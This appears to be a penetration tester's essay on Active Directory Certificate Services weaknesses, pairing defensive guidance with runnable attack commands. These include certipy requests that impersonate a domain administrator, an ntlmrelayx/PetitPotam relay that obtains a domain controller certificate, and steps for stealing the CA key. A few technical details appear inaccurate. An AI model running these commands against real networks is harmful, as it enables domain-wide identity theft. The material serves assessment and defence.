# ADCS security assessment: the forest lets a template decide who may assert an identity, and nobody treats that as a security decision

ADCS is not misconfigured by accident -- it is configured the way an attacker would configure it, because the people configuring it were told "make certificates work" and never told "certificates are domain-wide trust decisions." An 800-line GUI product bolted onto a template system inherited from Windows 2000 produces exactly one kind of estate: one where, in most forests I have assessed, the path from authenticated user to Domain Admin runs through the certificate server, not through the domain controller. What follows works that surface at four layers: the enrollment mechanics that make each ESC class possible, the enumeration discipline that decides whether you find them, the relay economy that turns ADCS into a domain compromise primitive, and the persistence reality that outlives every remediation the client is used to running. The ESC taxonomy is vocabulary. The finding is always a trust decision someone made in 2009 and never revisited.

## ESC1 is an authorization bug wearing a crypto costume

The canonical finding is an enrollment template with `ENROLLEE_SUPPLIES_SUBJECT` (the `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` bit, 0x1, of the `msPKI-Certificate-Name-Flag` attribute) set, enrollment rights granted to Domain Users or Authenticated Users, and an EKU list containing Client Authentication (OID 1.3.6.1.5.5.7.3.2) or -- the jackpot -- the Any Purpose EKU (2.5.29.37.0) or no EKU constraint at all. The mechanism is trivial to state: the CA signs whatever subject the requester puts in the CSR, so I request a certificate with the UPN of a Domain Admin in the SAN, and PKINIT accepts the UPN from the cert because that is how smartcard logon works -- the certificate is the authentication factor, the subject is the identity claim. The whole chain in two commands:

```
certipy find -u jdoe@corp.local -p 'Summer2026!' -stdout
certipy req -u jdoe@corp.local -p 'Summer2026!' -ca CORP-CA \
  -template CorpUserAuth -upn administrator@corp.local
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.11
```

What deserves the analytical weight is not the flag but what its presence means: the organization decided that whoever chooses the subject name in the request is the person authorized to hold that identity. Reasonable for machine auto-enrollment, catastrophic for a template left open to Domain Users. Who revisits that enrollment decision ten years later? In practice, nobody. The deeper reading is that ESC1 through ESC8 are not eight bugs -- they are one taxonomy of "who is trusted to assert what, at which stage of enrollment": assertion of subject (ESC1), assertion of EKU applicability (ESC2, ESC3), enrollment-agent chains (ESC3), CA-level trust decisions (ESC5, ESC6, ESC7), and relay abuse across the protocol itself (ESC8). Memorize flags without the model and you will find three templates and miss the CA flag that makes all of them irrelevant, in both directions.

## Enumeration is where the engagement is won

Certipy, PSPKIAudit, `certutil -TInfo -v`, and the ADCSTemplate PowerShell module all get you data, but the discipline matters more than the tool. I maintain four inventories, and skipping any one has cost me findings. First, the CA objects in AD: `pKIEnrollmentService` objects under the Configuration partition's Enrollment Services container, `pKICertificateTemplate` objects, and the NTAuth store (object class `pKIEnrollmentService` under `CN=NTAuthCertificates,CN=Public Key Services`) that decides which CAs can authenticate principals to the domain at all. Second, template ACLs -- enrollment and autoenrollment rights, resolved transitively, because the group that matters is usually nested.

Third, CA registry flags and template schema versions: `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6) turns every template into ESC1 regardless of the template's own settings, so assess the CA before the templates or you score the templates wrong. Fourth, the HTTP surface: CertSrv web enrollment and the CES/CSEP endpoints (typically `/certsrv/` and `ADCS_<CA-name>/_CES_Kerberos/`). The NTAuth point is underappreciated: I have seen an acquisition leave a subsidiary's CA certificate in NTAuthSTORE years after the subsidiary was decommissioned. That is not a misconfiguration -- it is unexploded ordnance with a five-year fuse, and no template audit will ever find it.

## ESC8 and the relay economy

Web Enrollment and CES over NTLM are the finding that turns ADCS from "privesc for people with a workstation" into "domain compromise from any host that can induce an NTLM authentication." The coercion family -- MS-RPRN `RpcRemoteFindFirstPrinterChangeNotification`, MS-EFSR `EfsRpcOpenFileRaw` (PetitPotam), MS-DFSNM -- gets a domain controller to authenticate NTLM to a URL you control; the ADCS HTTP endpoint accepts the relayed authentication and issues a certificate for the DC's machine account. A DC certificate via the `DomainController` template family, then PKINIT as the DC:

```
# from the listener: relay to the CA's web endpoint
ntlmrelayx.py -t https://CA01.corp.local/certsrv/certfnsh.asp \
  --adcs --template DomainController -smb2support
# coerce the DC at you
petitpotam.py -d corp.local LISTENER_IP DC01.corp.local
```

That cert yields a TGT for the DC, and from a DC certificate the remaining steps to DRSUAPI replication or a straight DA cert are bookkeeping.

## The quietest route in the report

The defenders' recurring mistake is treating ESC8 as an ADCS problem. It is an NTLM problem that happens to have a high-value endpoint.

Fix it at the protocol layer: disable NTLM on the CA's IIS bindings, require Kerberos on the CES virtual directories, and enable Extended Protection for Authentication on IIS -- the template fixes alone leave the relay surface standing. The economics matter when you plan engagements: coercion is cheap, driven by unauthenticated RPC input on the DC, and leaves almost nothing in the DC logs compared to the noise of a Kerberoasting campaign. It is my quietest route to the top and my hardest finding to write, because the logs that would have caught it were never configured to exist.

## Persistence: the golden certificate and the reset nobody has ever run

A certificate minted from a domain-authenticating template is a persistence primitive that outlives every password rotation in the forest. PKINIT cert logons appear as 4768 with a pre-auth type of 15 (PKINIT) rather than 2, but almost nobody alerts on unusual UPNs in cert-based TGT requests, because nobody has inventoried which UPNs are legitimate for cert logon. The endgame version is the golden certificate: steal the CA's private key from the CA host (DPAPI-protected under the CA service account, recoverable as local admin with tools like SharpDPAPI or mimikatz's `dpapi::capi`), then forge certificates for any identity at will -- `mimikatz` or Certipy can sign a cert whose UPN is `administrator` and PKINIT accepts it against the NTAuth-anchored CA cert. The honest remediation framing is the one clients hate: a stolen CA key requires revoking the CA certificate and re-issuing the CA key -- the ADCS equivalent of the KRBTGT double reset -- and in twelve years I have not met a client who had ever run that procedure, because they had never had to. Certificates issued before the revocation with unexpired validity remain usable unless the CRL discipline was configured to say otherwise, and most CAs publish CRLs on week-long intervals at best.

## A trust map, not a list of ESC numbers

| Layer | What I enumerate | Artifact of failure | Typical severity driver |
|---|---|---|---|
| CA objects | NTAuth store, CA registry flags, CRL config | stale acquired CA, EDITF flags | fleet-wide identity minting |
| Templates | name flags, EKUs, ACLs, schema version | ENROLLEE_SUPPLIES_SUBJECT + open enrollment | authenticated user to DA |
| Endpoints | CertSrv/CES bindings, auth providers | NTLM on `/certsrv/` | relay to DC cert |
| Host | CA private key protection, local admin | DPAPI-recoverable CA key | persistence past full reset |

Every line in the report converts to a named owner and a ticket: which principals can assert which identities through which issuance paths, which of those paths are logged, and which survive the incident response the client actually plans to run. A forest where Domain Users can enroll a SAN-supplied client-auth cert is not one medium finding -- it is the statement that the certificate layer authorizes every user to mint identity, and everything downstream inherits that decision. I have watched remediation programs fix ESC1 and leave the CA flags and NTAuth store untouched, then watched the same class of compromise recur within a year through the un-fixed paths. One telco back-office assessment still stings: every template scored clean, and the entire compromise path lived in one `EDITF_ATTRIBUTESUBJECTALTNAME2` flag on the CA itself -- set by a vendor during a 2018 PKI migration and visible only because I ran `certutil -getreg` on the CA host, not because any template scan flagged it. Audit the decision, not the checkboxes.

## What remains observable when the cert path works

Certificate attacks are quiet by design, so the telemetry has to be built deliberately. What I actually deploy against the class: 4768 with pre-auth type 15 (PKINIT) baselined against a whitelist of legitimate cert-authenticating principals; directory Service auditing on the template objects (Event 5136 on `pKICertificateTemplate` attribute changes, especially `msPKI-Certificate-Name-Flag` and `msPKI-Certificate-Application-Policy`); Microsoft-Windows-CertificationAuthority/Analytic on the CA for issuance requests with SANs; and SACLs on NTAuthCertificates for any modification -- which should never happen outside a planned CA change. Certificate request auditing (the `AuditCertification` subcategory and Windows Hello-era 4887/4886-class events from the CA's security log) answers "who minted what," and its absence is itself the finding I write most often. Distinguish signal from noise early: autoenrollment machine renewals are constant and harmless; a user principal enrolling against a machine template, or any issuance where the SAN UPN differs from the requester's own identity, is the attack in motion and is nearly false-positive free. The asymmetry that defines the defense: an attacker who can mint identity needs no malware, no beacon, and no stolen password -- the only thing standing between them and your forest is the enrollment configuration and whether you ever look at it.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
